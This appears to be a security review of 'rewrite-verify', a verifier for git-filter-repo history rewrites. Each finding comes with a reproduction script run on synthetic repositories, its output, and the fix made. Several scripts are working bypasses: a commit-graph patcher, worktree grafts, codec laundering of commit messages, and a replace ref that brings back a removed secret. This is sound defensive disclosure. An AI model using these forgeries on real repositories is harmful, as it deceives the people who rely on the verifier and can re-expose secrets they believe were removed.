# Security review: rewrite-verify

The claim under test: "it cannot pass wrongly; it fails closed; only exit 0 means verified".
Environment: git 2.43.0, Python 3.12.3, git-filter-repo 2.47.0 from `.venv/bin`. All repositories
are synthetic and live in `mktemp -d` directories. Every finding below comes with the script that
was run and the output it actually produced.

## Summary

| # | Severity | Finding |
|---|---|---|
| 1 | CRITICAL | A forged `commit-graph` in POST, or `info/grafts` in the common dir of a POST worktree, makes the verifier drop a merge parent and still exit 0 |
| 2 | CRITICAL | A commit with a Python-only `encoding` header (e.g. `unicode_escape`) lets POST rewrite the message and still exit 0 |
| 3 | MAJOR | `encoding undefined` (or `punycode`) on a PRE commit crashes the verifier with a traceback and exit 1, even on an honest rewrite |
| 4 | MAJOR | A `replace_text` replacement with a bad group reference crashes with a traceback and exit 1 instead of BAD_INPUT (3) |
| 5 | MAJOR | A POST that is missing blob objects passes (exit 0) |
| 6 | MAJOR | A replace ref in POST brings the removed secret back for every git command, and the verifier still exits 0 (it only prints a note) |
| 7 | MAJOR | `remove_globs` does not match filter-repo's `--path-glob` semantics, so honest rewrites fail |
| 8 | MINOR | An empty directory added in POST passes silently |

Counts: CRITICAL 2, MAJOR 5, MINOR 1.

All scripts source this helper:

```sh
# common.sh
REPO=${REPO:?set REPO to this checkout}   # W is a scratch directory
export HOME=$W/.home; mkdir -p $HOME
export GIT_CONFIG_NOSYSTEM=1
export GIT_AUTHOR_NAME="Ada Example" GIT_AUTHOR_EMAIL=ada@example.invalid
export GIT_COMMITTER_NAME="Ada Example" GIT_COMMITTER_EMAIL=ada@example.invalid
export GIT_AUTHOR_DATE="1700000000 +0000" GIT_COMMITTER_DATE="1700000000 +0000"
RV=$REPO/.venv/bin/rewrite-verify
FR=$REPO/.venv/bin/git-filter-repo
git config --global init.defaultBranch main
tick(){ n=$((${n:-0}+100)); export GIT_AUTHOR_DATE="$((1700000000+n)) +0000" GIT_COMMITTER_DATE="$((1700000000+n)) +0000"; }
```

---

## 1. CRITICAL: expected merge parents come from git ancestry that POST controls

**Root cause.** `engine.py:298` (`_trim_parents`) decides whether a pruned parent is redundant by
calling `self.post.is_ancestor(img, img2)`. That method, at `gitrepo.py:223-235`, runs
`git merge-base --is-ancestor` inside POST. That git command trusts POST's
`objects/info/commit-graph`, which is never verified. It also trusts `info/grafts` in the
*common* dir. The graft check at `gitrepo.py:113-115` only looks at `<git-dir>/info/grafts`,
which is `.git/worktrees/<name>` for a linked worktree. The verifier reads every commit's real
parents with `cat-file`, but the *expected* parent list is built from the lie, so the two agree.

**Attack.** PRE has an octopus merge `M = [A, X, S1]`, where `S1` only adds `secrets/key`, so
filter-repo prunes it and it maps to `S0'`. The honest POST keeps `M' = [A', X', S0']`. The
forged POST drops `S0'`, which throws away a whole merged line of history. A patched
commit-graph then claims `A0'` (A's parent) has `S0'` as a parent.

### 1a. Forged commit-graph, plain bare POST (no grafts, no replace refs, not a worktree)

`cgpatch1.py` rewrites parent1 of one commit in the CDAT chunk. The checksum is left stale;
git does not check it when it loads the graph.

```python
import struct, sys

path, child, extra = sys.argv[1], bytes.fromhex(sys.argv[2]), bytes.fromhex(sys.argv[3])
b = bytearray(open(path, "rb").read())
assert b[:4] == b"CGPH"
nch = b[6]
chunks = {}
for i in range(nch + 1):
    cid = bytes(b[8 + 12 * i : 12 + 12 * i])
    chunks[cid] = struct.unpack(">Q", b[12 + 12 * i : 20 + 12 * i])[0]
oidl, cdat = chunks[b"OIDL"], chunks[b"CDAT"]
n = (cdat - oidl) // 20
oids = [bytes(b[oidl + 20 * i : oidl + 20 * i + 20]) for i in range(n)]
ci, ei = oids.index(child), oids.index(extra)
e = cdat + 36 * ci
b[e + 20 : e + 24] = struct.pack(">I", ei)
open(path, "wb").write(b)
```

```sh
. $W/common.sh
D=$(mktemp -d $W/f1d.XXXX); cd $D
git init -q pre; cd pre
echo base > base.txt; git add .; tick; git commit -qm R; R=$(git rev-parse HEAD)
git checkout -qb x; echo x > x.txt; git add .; tick; git commit -qm X
git checkout -qb s $R; echo s0 > s0.txt; git add .; tick; git commit -qm S0
mkdir secrets; echo k > secrets/key; git add .; tick; git commit -qm "S1 add key"
git checkout -q main; echo a0 > a0.txt; git add .; tick; git commit -qm A0
echo a > a.txt; git add .; tick; git commit -qm A
tick; git merge -q --no-ff -m "Octopus" x s >/dev/null
git branch -qD x s
cd ..
printf 'remove_paths = ["secrets/"]\n' > filter.toml
git clone -q --no-local pre honest
(cd honest && $FR --invert-paths --path secrets/ --quiet >/dev/null 2>&1)
cp honest/.git/filter-repo/commit-map honest.map
echo "== honest POST"; $RV pre honest --commit-map honest.map --filter filter.toml; echo "exit $?"
# attack: a plain (non-worktree) POST whose octopus lost its third parent
git init -q --bare attack.git
git -C honest push -q ../attack.git main
cd attack.git
M1=$(git rev-parse main); T=$(git rev-parse "main^{tree}")
P1=$(git rev-parse main^1); P2=$(git rev-parse main^2); P3=$(git rev-parse main^3); A0=$(git rev-parse main^1^)
git cat-file commit main | sed '1,/^$/d' > ../msg
eval "$(git log -1 --format='export GIT_AUTHOR_DATE="%ad" GIT_COMMITTER_DATE="%cd"' --date=raw main)"
M2=$(git commit-tree $T -p $P1 -p $P2 -F ../msg)
git update-ref refs/heads/main $M2
# forged commit-graph: A0' claims S0' as its parent (S0' kept as an unreachable object)
{ git rev-list main; echo $P3; } | git commit-graph write --stdin-commits
chmod u+w objects/info/commit-graph
python3 $W/cgpatch1.py objects/info/commit-graph $A0 $P3
cd ..
sed "s/$M1/$M2/" honest.map > attack.map
echo "== attack POST (plain bare repo, no grafts, no replace refs, not a worktree)"
$RV pre attack.git --commit-map attack.map --filter filter.toml; echo "exit $?"
echo "== control: same POST with the commit-graph deleted"
cp -r attack.git control.git; rm control.git/objects/info/commit-graph
$RV pre control.git --commit-map attack.map --filter filter.toml; echo "exit $?"
echo "== raw parents of POST main:"; git -C attack.git cat-file commit main | grep ^parent
```

Output:

```
== honest POST
PASS: 7 commits checked (1 pruned as empty), 1 refs
exit 0
patched 860676685b59 parent1 -> bc69dd67a9cf
== attack POST (plain bare repo, no grafts, no replace refs, not a worktree)
PASS: 7 commits checked (1 pruned as empty), 1 refs
exit 0
== control: same POST with the commit-graph deleted
VIOLATION parent-dropped
  commit  f19349b6d2c3496b67b2cc4e1761f218b3ea1d3f -> f2335fcaf4fce728ed753dec1e508fb2d46ce590  "Octopus"
  detail  expected parents ['c2c29ab7eb66', '94a23e1fbe05', 'bc69dd67a9cf'], post has ['c2c29ab7eb66', '94a23e1fbe05']
FAIL: 1 violation(s); reached 7 commits checked (1 pruned as empty), 0 refs
exit 1
== raw parents of POST main:
parent c2c29ab7eb664e717e875ca2cefae18c7990d28b
parent 94a23e1fbe053892439d4be989834cb8757db23c
```

The forgery has to sit one hop below the commit passed to `merge-base`: git parses commits named
on the command line from the object itself and only uses the graph for commits it reaches while
walking. A first attempt that patched `A'` directly held (rc 1).

### 1b. Same attack with grafts in a worktree's common dir

`f1.sh` builds the same shape without `A0`. It writes `$P1 $(P1^) $P3` to
`attack/.git/info/grafts` and hands the verifier `git worktree add --detach ../post-wt`.

```
== attack, plain repo (control)
VIOLATION parent-dropped ... exit 1
== attack, main worktree with grafts (control)
BAD_INPUT: post attack: info/grafts rewrites parents; remove it first
exit 3
== attack, linked worktree
PASS: 6 commits checked (1 pruned as empty), 1 refs
exit 0
== truth: parents of main in POST (raw object)
parent 05252614a80667737e37e08ba97fd771a0e570d7
parent 94a23e1fbe053892439d4be989834cb8757db23c
```

**Fix direction.** Compute POST ancestry from the parents the verifier has already checked, using
its own map of images. Do not ask git in POST. Failing that, run with `-c core.commitGraph=false`
and refuse grafts found through `rev-parse --git-common-dir`. The same trust sits in PRE's
`rev_list` and `is_ancestor`; that is less important because PRE is the trusted side.

---

## 2. CRITICAL: Python-only codecs let POST rewrite a message

**Root cause.** In `engine.py:398-417`, when PRE has an `encoding` header and POST has none, the
verifier decodes the PRE message with *any* Python codec that decodes bytes. That includes
`unicode_escape`, `raw_unicode_escape`, `idna` and `utf-8-sig`. iconv does not know these names,
so fast-export keeps the header and the bytes (observed below). POST can therefore drop the
header and store Python's "decoded" text, which is a visible edit of the message. DESIGN §3.6a
says "Every disagreement fails closed ... never a false PASS". This case contradicts that.
The precondition is a PRE commit that carries such a header.

```sh
. $W/common.sh
D=$(mktemp -d $W/f2.XXXX); cd $D
git init -q pre; cd pre
echo hi > README; mkdir secrets; echo k > secrets/key; git add .
T=$(git write-tree)
printf 'tree %s\nauthor Ada Example <ada@example.invalid> 1700000000 +0000\ncommitter Ada Example <ada@example.invalid> 1700000000 +0000\nencoding unicode_escape\n\nDeploy approved by: \\x4d\\x61\\x6c\\x6c\\x6f\\x72\\x79\n' $T > ../c.raw
C=$(git hash-object -t commit -w --literally ../c.raw)
git update-ref refs/heads/main $C
echo "== pre commit (raw)"; git cat-file commit main
cd ..
printf 'remove_paths = ["secrets/"]\n' > filter.toml
git clone -q --no-local pre honest
(cd honest && $FR --invert-paths --path secrets/ --quiet >/dev/null 2>&1)
echo "== what filter-repo wrote (raw)"; git -C honest cat-file commit main
cp honest/.git/filter-repo/commit-map honest.map
echo "== honest"; $RV pre honest --commit-map honest.map --filter filter.toml; echo "exit $?"
# forged POST: header dropped, message "decoded"
git init -q --bare attack.git
H=$(git -C honest rev-parse main); HT=$(git -C honest rev-parse "main^{tree}")
git -C honest push -q ../attack.git main
printf 'tree %s\nauthor Ada Example <ada@example.invalid> 1700000000 +0000\ncommitter Ada Example <ada@example.invalid> 1700000000 +0000\n\nDeploy approved by: Mallory\n' $HT > f.raw
F=$(git -C attack.git hash-object -t commit -w --literally --stdin < f.raw)
git -C attack.git update-ref refs/heads/main $F
sed "s/$H/$F/" honest.map > attack.map
echo "== forged POST (raw)"; git -C attack.git cat-file commit main
echo "== forged"; $RV pre attack.git --commit-map attack.map --filter filter.toml; echo "exit $?"
echo "== git log in PRE vs POST"; git -C pre log -1 --format=%B main; git -C attack.git log -1 --format=%B main
```

Output:

```
== what filter-repo wrote (raw)
...
encoding unicode_escape

Deploy approved by: \x4d\x61\x6c\x6c\x6f\x72\x79
== honest
PASS: 1 commits checked (0 pruned as empty), 1 refs
exit 0
== forged POST (raw)
...
Deploy approved by: Mallory
== forged
note: re-encoded: 8036e2e8... message unicode_escape -> UTF-8, encoding header dropped
PASS: 1 commits checked (0 pruned as empty), 1 refs
exit 0
== git log in PRE vs POST
Deploy approved by: \x4d\x61\x6c\x6c\x6f\x72\x79

Deploy approved by: Mallory
```

**Fix direction.** Only accept a dropped header for an allow-list of real charset codecs, checked
with `codecs.lookup(enc)._is_text_encoding` plus a charset allow-list. Anything else should be
UNCLASSIFIABLE.

---

## 3. MAJOR: `encoding undefined` crashes the verifier (traceback, exit 1)

**Root cause.** `objects.py:57-59` (`Commit.subject`) catches `(LookupError, UnicodeDecodeError)`.
The `undefined` and `punycode` codecs raise a plain `UnicodeError`, which neither clause catches.
`subject` is evaluated for *every* kept or pruned commit (`engine.py:336`, `engine.py:440`), so an
honest rewrite crashes too. `engine.py:406` has the same gap. The exit code is 1, which claims
"VIOLATION"; DESIGN §2 requires 4.

```sh
. $W/common.sh
D=$(mktemp -d $W/f3.XXXX); cd $D
git init -q pre; cd pre
echo hi > README; mkdir secrets; echo k > secrets/key; git add .
T=$(git write-tree)
printf 'tree %s\nauthor Ada Example <ada@example.invalid> 1700000000 +0000\ncommitter Ada Example <ada@example.invalid> 1700000000 +0000\nencoding undefined\n\nInitial\n' $T > ../c.raw
git update-ref refs/heads/main $(git hash-object -t commit -w --literally ../c.raw)
cd ..
printf 'remove_paths = ["secrets/"]\n' > filter.toml
git clone -q --no-local pre honest
(cd honest && $FR --invert-paths --path secrets/ --quiet >/dev/null 2>&1)
echo "== filter-repo output header:"; git -C honest cat-file commit main | grep encoding
$RV pre honest --commit-map honest/.git/filter-repo/commit-map --filter filter.toml; echo "exit $?"
```

Output (trimmed):

```
== filter-repo output header:
encoding undefined
Traceback (most recent call last):
  ...
  File ".../engine.py", line 440, in _check_kept
    base: dict[str, str | None] = dict(pre_commit=c.oid, post_commit=new, subject=c.subject)
  File ".../objects.py", line 57, in subject
  ...
UnicodeError: undefined encoding
exit 1
```

---

## 4. MAJOR: a bad replacement template crashes (traceback, exit 1)

**Root cause.** `filterspec.py:125-129` compiles the regex but never checks the replacement
template. `regex.sub` in `filterspec.py:85` then raises `re.error` while blobs are being checked,
and the CLI (`cli.py:70-81`) does not catch it. The README promises that invalid regexes exit 3.
filter-repo itself crashes on this rule, so no honest rewrite with it can exist. The script uses
PRE as its own POST with an identity commit-map.

```sh
. $W/common.sh
D=$(mktemp -d $W/f4.XXXX); cd $D
git init -q pre; cd pre; echo "pw=hunter2" > app.cfg; git add .; tick; git commit -qm init; cd ..
printf 'replace_text = ["regex:hunter(2)==>\\\\2"]\n' > filter.toml; cat filter.toml
printf 'regex:hunter(2)==>\\2\n' > rules.txt
git clone -q --no-local pre post
(cd post && $FR --replace-text ../rules.txt --quiet 2>&1 | tail -1)
ls post/.git/filter-repo/commit-map 2>/dev/null || { echo "(filter-repo crashed; use an identity commit-map)"; printf 'old                                      new\n%s %s\n' $(git -C pre rev-parse main) $(git -C pre rev-parse main) > map; }
$RV pre pre --commit-map map --filter filter.toml; echo "exit $?"
```

Output:

```
replace_text = ["regex:hunter(2)==>\\2"]
fast-import: dumping crash report to .git/fast_import_crash_3767890
(filter-repo crashed; use an identity commit-map)
Traceback (most recent call last):
  ...
re.error: invalid group reference 2 at position 1
exit 1
```

Fix direction: validate the template at parse time, for example with
`pattern.sub(repl, b"")` plus `re._parser.parse_template`, or by applying it to a synthetic
match. Also give `cli.main` a catch-all that exits 4.

---

## 5. MAJOR: a POST missing blob objects passes

**Root cause.** A blob is accepted by comparing ids only (`engine.py:241-242`). The POST blob is
read only to build the detail text of a violation (`engine.py:262`), and nothing checks that
POST is complete. The README says both repositories "must be complete"; only shallow clones and
grafts are actually refused.

```sh
. $W/common.sh
D=$(mktemp -d $W/f5.XXXX); cd $D
git init -q pre; cd pre; echo "important content" > README; mkdir secrets; echo k > secrets/key; git add .; tick; git commit -qm init; cd ..
printf 'remove_paths = ["secrets/"]\n' > filter.toml
git clone -q --no-local pre honest
(cd honest && $FR --invert-paths --path secrets/ --quiet >/dev/null 2>&1)
git init -q --bare attack.git
git -C honest rev-list --objects --all | cut -d' ' -f1 | git -C honest pack-objects --stdout | git -C attack.git unpack-objects -q
git -C attack.git update-ref refs/heads/main $(git -C honest rev-parse main)
B=$(git -C attack.git rev-parse main:README); rm attack.git/objects/${B:0:2}/${B:2}
echo "== README blob $B removed from POST"
$RV pre attack.git --commit-map honest/.git/filter-repo/commit-map --filter filter.toml; echo "exit $?"
echo "== git fsck POST:"; git -C attack.git fsck 2>&1 | tail -2
echo "== git show main:README in POST:"; git -C attack.git show main:README; echo "rc $?"
```

Output:

```
== README blob 24013f7d4de4b5143b03c76db8656625c00798d2 removed from POST
PASS: 1 commits checked (0 pruned as empty), 1 refs
exit 0
== git fsck POST:
missing blob 24013f7d4de4b5143b03c76db8656625c00798d2
== git show main:README in POST:
fatal: bad object main:README
```

Rated MAJOR rather than CRITICAL because `git push` of such a POST fails loudly. In a workflow of
"verify, then delete the old clone", though, the content is lost. Fix direction: check that every
post entry exists with the expected type (`cat-file --batch-check`), or run
`git fsck --connectivity-only` on POST.

---

## 6. MAJOR: a replace ref in POST brings the secret back, and the result is still exit 0

**Root cause.** Replace refs in PRE are refused (`gitrepo.py:130-139`). In POST they are only
printed as an "out of scope" note (`engine.py:596-599`), and the verifier reads POST with replace
refs turned off. Every ordinary git command in POST honours them, and `push --mirror` sends them.
The limit is documented, but it breaks "only exit 0 means verified": the verified POST shows the
removed secret.

```sh
. $W/common.sh
D=$(mktemp -d $W/f6.XXXX); cd $D
git init -q pre; cd pre; echo readme > README; mkdir secrets; echo "AKIA-LIVE-KEY" > secrets/key; git add .; tick; git commit -qm init; cd ..
printf 'remove_paths = ["secrets/"]\n' > filter.toml
git clone -q --no-local pre post
(cd post && $FR --invert-paths --path secrets/ --quiet >/dev/null 2>&1)
git -C post fetch -q ../pre main:refs/pre-tmp && git -C post replace $(git -C post rev-parse main) $(git -C post rev-parse refs/pre-tmp) && git -C post update-ref -d refs/pre-tmp
$RV pre post --commit-map post/.git/filter-repo/commit-map --filter filter.toml; echo "exit $?"
echo "== in POST: git show main:secrets/key"; git -C post show main:secrets/key
echo "== in POST: git ls-tree -r main"; git -C post ls-tree -r --name-only main
```

Output:

```
note: out of scope (post, not checked): refs/replace/cd739999994f1bca1dd69ff9c1458aefce35c35e
PASS: 1 commits checked (0 pruned as empty), 1 refs
exit 0
== in POST: git show main:secrets/key
AKIA-LIVE-KEY
== in POST: git ls-tree -r main
README
secrets/key
```

Fix direction: refuse `refs/replace/` in POST as well, the same way as in PRE (exit 4).

---

## 7. MAJOR: `remove_globs` is not filter-repo's `--path-glob`, so honest rewrites fail

**Root cause.** filter-repo's `AppendFilter` (`git_filter_repo.py:1801-1804`) adds `G + "/*"` for
every `--path-glob G` that does not end in `*` (or `G + "*"` when G ends in `/`). A glob therefore
also removes everything under a directory it names. `filterspec.py:72` only runs
`fnmatchcase(path, G)`. DESIGN §1.2 says `remove_globs` "mirrors `--invert-paths --path-glob G`",
which is false. The result is a wrong verdict: exit 1 on an honest run. It is not a false pass,
because the verifier removes a subset of what filter-repo removes.

```sh
. $W/common.sh
D=$(mktemp -d $W/f7.XXXX); cd $D
git init -q pre; cd pre; echo readme > README; mkdir -p vendor/lib; echo x > vendor/lib/x.js; git add .; tick; git commit -qm init; cd ..
printf 'remove_globs = ["vendor"]\n' > filter.toml
git clone -q --no-local pre post
(cd post && $FR --invert-paths --path-glob vendor --quiet >/dev/null 2>&1)
echo "== POST files after honest 'git filter-repo --invert-paths --path-glob vendor':"; git -C post ls-tree -r --name-only main
$RV pre post --commit-map post/.git/filter-repo/commit-map --filter filter.toml; echo "exit $?"
```

Output:

```
== POST files after honest 'git filter-repo --invert-paths --path-glob vendor':
README
VIOLATION removed-undeclared
  commit  a9b6232f... -> cd739999...  "init"
  path    vendor/lib/x.js
  detail  pre has 100644 587be6b4c3f9
FAIL: 1 violation(s); reached 1 commits checked (0 pruned as empty), 0 refs
exit 1
```

---

## 8. MINOR: an empty directory added in POST passes silently

**Root cause.** `_absent_expected` (`engine.py:194-199`) recurses into a POST-only tree and finds no
entries, so it reports nothing and prints no note. The POST tree id differs from what filter-repo
would write (fast-import never writes empty trees). The change is harmless to a checkout, but it
is an undeclared structural change with no trace. The same empty tree placed at a declared-removed
path *is* flagged (`not-removed`), which is inconsistent.

```sh
. $W/common.sh
D=$(mktemp -d $W/f8.XXXX); cd $D
git init -q pre; cd pre; echo readme > README; mkdir secrets; echo k > secrets/key; git add .; tick; git commit -qm init; cd ..
printf 'remove_paths = ["secrets/"]\n' > filter.toml
git clone -q --no-local pre honest
(cd honest && $FR --invert-paths --path secrets/ --quiet >/dev/null 2>&1)
git init -q --bare attack.git; git -C honest push -q ../attack.git main; cd attack.git
H=$(git rev-parse main)
E=$(git mktree </dev/null)
B=$(git rev-parse main:README)
T=$(printf '100644 blob %s\tREADME\n040000 tree %s\tUNDECLARED-DIR\n' $B $E | git mktree)
git cat-file commit main | sed '1,/^$/d' > ../msg
eval "$(git log -1 --format='export GIT_AUTHOR_DATE="%ad" GIT_COMMITTER_DATE="%cd"' --date=raw main)"
N=$(git commit-tree $T -F ../msg); git update-ref refs/heads/main $N; cd ..
sed "s/$H/$N/" honest/.git/filter-repo/commit-map > attack.map
echo "== POST tree:"; git -C attack.git ls-tree main
$RV pre attack.git --commit-map attack.map --filter filter.toml; echo "exit $?"
```

Output:

```
== POST tree:
100644 blob 8178c76d...	README
040000 tree 4b825dc6...	UNDECLARED-DIR
PASS: 1 commits checked (0 pruned as empty), 1 refs
exit 0
```

---

## Tried, held

These were exercised with a payload and the verifier behaved correctly:

- Octopus with a dropped parent in a plain POST: `parent-dropped` (control in 1a and 1b).
- Grafts in POST's own git dir: BAD_INPUT (control in 1b).
- Forged commit-graph that lies about a commit passed straight to `merge-base`: held, because
  git parses those commits from the object. Only the one-hop-deeper forgery in 1a works.
- `encoding undefined` kept honestly by filter-repo: the header is preserved, but the verifier
  crashes (finding 3).
- An annotated tag of a tree, a lightweight tag of a blob, and a tag of a tag in PRE: all
  UNCLASSIFIABLE (exit 4), as DESIGN says (`f9.sh`).
- The honest filter-repo rewrites in every script above: PASS.

Checked by reading the code against filter-repo 2.47.0 only (no payload was built, so these are
not claims that the verifier is correct):

- `filename_matches` (`secrets` vs `secrets.txt`, trailing `/`); the order of literal then regex
  `replace_text` rules; the 8192-byte NUL binary sniff; `glob:` translation. All match
  `git_filter_repo.py:3834-3846` and `3816-3828`.
- `_maybe_trim_extra_parents` duplicate and ancestor rules: consistent, apart from the
  ancestry source (finding 1).
- The tree memo keyed on (pre, post, prefix): all path-dependent decisions use the full path,
  which includes the prefix, so no stale verdict across prefixes was found.
- Injected commits: every POST ref tip must equal an image, and every image's parents are
  compared exactly, so the structure admits no injection path other than finding 1. Extra
  commit-map `old` entries that are not in PRE do not open one either.
- Commit-map: two olds mapping to one new are refused; mixed widths and uppercase hex are
  refused.
- Timezone-only changes and one-sided identity edits: compared byte for byte on both roles
  (`engine.py:346-367`).
- Signatures: any signature in POST is `signature-added`; a fake PGP block appended to a tag
  message makes `signed` true in POST, so it is flagged.
- SHA-1 collisions in blob ids: this would need a chosen-prefix collision, and git's sha1dc
  rejects known collision attacks. Theoretical only.
- `allow_message_whitespace = true` treats "a b" and "ab", or a moved line break, as
  whitespace-only. That is by design and opt-in, but it can change a subject or create a trailer
  line; worth documenting.
- A detached `HEAD` in POST at an arbitrary commit is not checked and not even noted
  (`for-each-ref` does not list HEAD). This is a lead only; no payload was built.

---

## Response (fixes)

Every finding was fixed. Each fix has a regression test in `tests/test_review_regressions.py` that rebuilds
the payload above on a synthetic repository. Each fix was then mutation-checked: the fix was
reverted, its test had to go red, and the file was restored byte-identical. 11 of 11 mutants
were killed.

| # | Fix | Test |
|---|---|---|
| 1 | `-c core.commitGraph=false` on every git call; `info/grafts` checked in `--git-common-dir` too (`gitrepo.py`) | `test_a_forged_commit_graph_cannot_hide_a_dropped_octopus_parent`, `test_grafts_in_a_worktrees_common_dir_are_refused` |
| 2 | Re-encoding accepted only from a fixed list of character sets (`engine.TRANSCODABLE`); any other codec name is UNCLASSIFIABLE | `test_a_python_only_codec_cannot_launder_a_message_edit` |
| 3 | `UnicodeError` (not only `UnicodeDecodeError`) caught when decoding a subject; the CLI maps any unexpected exception to exit 4 with its traceback | `test_an_encoding_python_cannot_decode_does_not_crash[undefined/punycode]`, `test_an_internal_error_is_unclassifiable_not_violation` |
| 4 | Replacement templates compiled when the filter is read (`pattern.sub(repl, b"")`) → BAD_INPUT | `test_a_bad_replacement_template_is_bad_input` (3 cases) |
| 5 | New check §3.9: `rev-list --objects --missing=print` over POST's checked refs → `object-missing` | `test_a_post_missing_a_blob_fails` |
| 6 | New check §3.10: a POST replace ref passes only as `refs/replace/<old>` → its image (filter-repo's own shape); anything else is `replace-ref` | `test_a_replace_ref_in_post_that_brings_content_back_fails`, `test_filter_repos_own_old_to_new_replace_refs_pass` |
| 7 | `remove_globs` adds filter-repo's `G/*` / `G*` extension | `test_a_glob_naming_a_directory_removes_everything_under_it` (3 globs), `test_a_glob_does_not_remove_a_sibling_it_does_not_name` |
| 8 | An empty tree in POST is `added` | `test_an_added_empty_directory_fails` |

The reviewer marked some "tried, held" items as checked by reading the code only. They were not
re-run as payloads.

The detached-`HEAD` lead was later built into a payload: a POST whose `HEAD` is detached at a
forged commit that carries the removed file again (`git show HEAD:<path>` prints the secret)
passed with exit 0. It is now checked (DESIGN.md §3.7a): a detached POST `HEAD` must name the
image of a checked PRE commit, which is where filter-repo leaves one, or it is `ref-unmapped` on
`HEAD`. Tests: `test_a_detached_post_head_on_an_unchecked_commit_fails`,
`test_a_detached_post_head_on_a_pre_rewrite_commit_says_so`,
`test_filter_repos_own_detached_head_passes`, `test_a_symbolic_post_head_adds_no_check_and_no_note`.
